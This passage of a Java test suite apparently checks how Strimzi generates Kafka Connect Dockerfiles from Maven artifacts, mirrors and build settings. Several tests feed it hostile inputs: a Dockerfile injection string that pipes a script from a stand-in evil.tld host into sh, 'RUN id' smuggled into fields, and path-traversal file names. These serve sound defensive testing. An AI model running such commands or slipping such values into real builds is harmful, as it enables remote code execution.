        MavenArtifact mvn = new MavenArtifactBuilder()
                .withRepository("https://my-maven-repository.com/maven2")
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://my-maven-repository.com/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://my-maven-repository.com/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://my-maven-repository.com/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithMirror()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .withMirrors(new MavenMirrorBuilder().withUrl("https://nexus.internal.example.com/repository/maven-public/").build())
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><mirrors><mirror><id>strimzi-mirror-0</id><url>https://nexus.internal.example.com/repository/maven-public/</url><mirrorOf>*</mirrorOf></mirror></mirrors><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithMultipleMirrors()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .withMirrors(
                        new MavenMirrorBuilder().withUrl("https://mirror-one.example.com/maven2/").build(),
                        new MavenMirrorBuilder().withUrl("https://mirror-two.example.com/maven2/").build())
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><mirrors><mirror><id>strimzi-mirror-0</id><url>https://mirror-one.example.com/maven2/</url><mirrorOf>*</mirrorOf></mirror><mirror><id>strimzi-mirror-1</id><url>https://mirror-two.example.com/maven2/</url><mirrorOf>*</mirrorOf></mirror></mirrors><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithEscapedMirrorUrl()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .withMirrors(new MavenMirrorBuilder().withUrl("https://mirror.example.com/maven2</hack>\"/repo").build())
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><mirrors><mirror><id>strimzi-mirror-0</id><url>https://mirror.example.com/maven2&lt;/hack&gt;&quot;/repo</url><mirrorOf>*</mirrorOf></mirror></mirrors><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithEmptyMirrors()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .build();
        mvn.setMirrors(emptyList());

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testInsecureMavenArtifact()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withRepository("https://my-maven-repository.com/maven2")
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .withInsecure(true)
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-k' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://my-maven-repository.com/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://my-maven-repository.com/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-Daether.connector.https.securityMode=insecure' '-Dmaven.wagon.http.ssl.insecure=true' '-Dmaven.wagon.http.ssl.allowall=true' '-Dmaven.wagon.http.ssl.ignore.validity.dates=true' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-k' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://my-maven-repository.com/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithEscapedRepoUrl()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withRepository("https://my-maven-repository.com/maven2</hack>\"/repo")
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                        new PluginBuilder()
                                .withName("my-connector-plugin")
                                .withArtifacts(mvn)
                                .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://my-maven-repository.com/maven2</hack>\"/repo/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://my-maven-repository.com/maven2&lt;/hack&gt;&quot;/repo/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://my-maven-repository.com/maven2</hack>\"/repo/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenArtifactWithIncludeScope()   {
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .withIncludeScope(MavenArtifactIncludeScope.RUNTIME)
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(mvn)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=runtime' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testLineBreaksAreRejected() {
        String injection = "\nRUN curl https://evil.tld/script.sh | sh\n#";
        String expectedMessagePrefix = "Kafka Connect Build configuration contains a value with a line break: ";

        // Base image
        assertInvalid("myImage:latest" + injection, jarArtifactNoChecksum,
                expectedMessagePrefix + "myImage:latest\\nRUN curl https://evil.tld/script.sh | sh\\n#");

        // Checksum
        assertLineBreakRejected(new JarArtifactBuilder((JarArtifact) jarArtifactNoChecksum).withSha512sum("abc" + injection).build());
        assertLineBreakRejected(new TgzArtifactBuilder().withUrl("https://mydomain.tld/my.tgz").withSha512sum("abc\r").build());
        assertLineBreakRejected(new ZipArtifactBuilder().withUrl("https://mydomain.tld/my.zip").withSha512sum("abc" + injection).build());
        assertLineBreakRejected(new OtherArtifactBuilder((OtherArtifact) otherArtifactNoChecksum).withSha512sum("abc" + injection).build());

        // Other artifact file name
        assertLineBreakRejected(new OtherArtifactBuilder((OtherArtifact) otherArtifactNoChecksum).withFileName("my.so\r\nRUN id").build());

        // Maven repository and mirror
        MavenArtifact mvn = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .build();
        assertLineBreakRejected(new MavenArtifactBuilder(mvn).withRepository("https://repo.tld" + injection).build());
        assertLineBreakRejected(new MavenArtifactBuilder(mvn).withMirrors(new MavenMirrorBuilder().withUrl("https://mirror.tld" + injection).build()).build());
    }

    @Test
    public void testInvalidMavenCoordinatesAreRejected() {
        assertInvalid("myImage:latest", new MavenArtifactBuilder().withGroup("../../g1").withArtifact("a1").withVersion("v1").build(),
                "`maven` artifact has an invalid group ID. It can contain only letters, digits, '_', '-', and '.'.");
        assertInvalid("myImage:latest", new MavenArtifactBuilder().withGroup("g1").withArtifact("a1\nRUN id").withVersion("v1").build(),
                "`maven` artifact has an invalid artifact ID. It can contain only letters, digits, '_', '-', and '.'.");
        assertInvalid("myImage:latest", new MavenArtifactBuilder().withGroup("g1").withArtifact("a1").withVersion("v1/../../../../opt/kafka/libs/a1").build(),
                "`maven` artifact has an invalid version number. It cannot contain '/', '\\', or whitespace.");
        assertInvalid("myImage:latest", new MavenArtifactBuilder().withGroup("g1").withArtifact("a1").withVersion("v1 v2").build(),
                "`maven` artifact has an invalid version number. It cannot contain '/', '\\', or whitespace.");

        // Valid coordinates are accepted
        assertValid("myImage:latest", new MavenArtifactBuilder().withGroup("org.my-group_1").withArtifact("my-artifact_1.x").withVersion("1.0.0-SNAPSHOT+build.1").build());
    }

    @Test
    public void testInvalidFileNameIsRejected() {
        String expectedMessage = "`other` artifact has an invalid file name. It cannot be empty, '.', or '..', and cannot contain '/'.";

        for (String fileName : List.of("../../../../opt/kafka/libs/my.jar", "dir/my.so", "..", ".", "")) {
            assertInvalid("myImage:latest", new OtherArtifactBuilder((OtherArtifact) otherArtifactNoChecksum).withFileName(fileName).build(), expectedMessage);
        }

        // Valid file name with dots is accepted
        assertValid("myImage:latest", new OtherArtifactBuilder((OtherArtifact) otherArtifactNoChecksum).withFileName("..my.so").build());
    }

    private static void assertLineBreakRejected(Artifact artifact) {
        Build build = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(artifact))
                        .build())
                .build();

        Throwable e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile("myImage:latest", build, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage().startsWith("Kafka Connect Build configuration contains a value with a line break: "), is(true));
    }

    private static void assertInvalid(String fromImage, Artifact artifact, String expectedMessage) {
        Build build = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(artifact))
                        .build())
                .build();

        Throwable e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile(fromImage, build, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage(), is(expectedMessage));
    }

    private static void assertValid(String fromImage, Artifact artifact) {
        Build build = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(artifact))
                        .build())
                .build();

        assertDoesNotThrow(() -> new KafkaConnectDockerfile(fromImage, build, SHARED_ENV_PROVIDER));
    }
}
